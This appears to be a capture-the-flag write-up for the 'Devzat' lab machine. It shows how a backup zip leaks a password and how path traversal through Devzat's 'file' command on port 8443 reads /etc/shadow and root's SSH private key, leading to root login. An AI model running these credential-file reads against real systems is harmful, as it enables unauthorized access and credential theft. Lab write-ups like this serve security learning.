---
icon: globe
description: Devzat file parameter abuse, backup discovery, path traversal, shadow file read, and root SSH key access.
layout:
  description:
    visible: false
---

# Devzat - 8443

### Port 8443 (Devzat - Production)

Port 8443 exposes a production Devzat instance. The `file` parameter can list files on the system as root, but this feature is password protected.

<figure><img src="../.gitbook/assets/image (1060).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/image (1061).png" alt=""><figcaption></figcaption></figure>

Trying _catherine_'s password fails. Search for files that _catherine_ can read on the system.

<figure><img src="../.gitbook/assets/{A4E497F5-2B49-410F-90C9-4D82F636AE17}.png" alt="" width="538"><figcaption></figcaption></figure>

### Search for files readable by Catherine

Find all files readable by _catherine_:

```bash
find / -user catherine -readable 2>/dev/null | grep -vE "cgroup|proc"
```

Two backup `.zip` files are found:

* `/var/backups/devzat-main.zip`
* `/var/backups/devzat-dev.zip`

Download the backup file `devzat-dev.zip` and filter its contents for passwords. A useful password is found: **`CeilingCatStillAThingIn2021?`**.

<figure><img src="../.gitbook/assets/image (1062).png" alt=""><figcaption></figcaption></figure>

Use this password to access `/etc/shadow` through the `file` parameter:

```bash
/file /etc/shadows CeilingCatStillAThingIn2021?
```

Although the password is correct, **path traversal** is required to gain full access. Use traversal to navigate the file system:

<figure><img src="../.gitbook/assets/{C6E89116-9630-4D34-BF14-E095C90265CF}.png" alt=""><figcaption></figcaption></figure>

```bash
/file ../../../../etc/shadow CeilingCatStillAThingIn2021?
```

The `/etc/shadow` file is successfully displayed as root.

<figure><img src="../.gitbook/assets/{C723D1E1-26FB-4AD1-88FB-08002433C16E}.png" alt=""><figcaption></figcaption></figure>

### SSH access as root

Use an additional path traversal to access root's SSH key:

```bash
/file ../../../../root/.ssh/id_rsa CeilingCatStillAThingIn2021?
```

<figure><img src="../.gitbook/assets/{3A3E604C-9EA9-4A18-9120-5441BD424A2C}.png" alt="" width="563"><figcaption></figcaption></figure>

Download the SSH key and log in as root.

<figure><img src="../.gitbook/assets/image (1063).png" alt=""><figcaption></figcaption></figure>
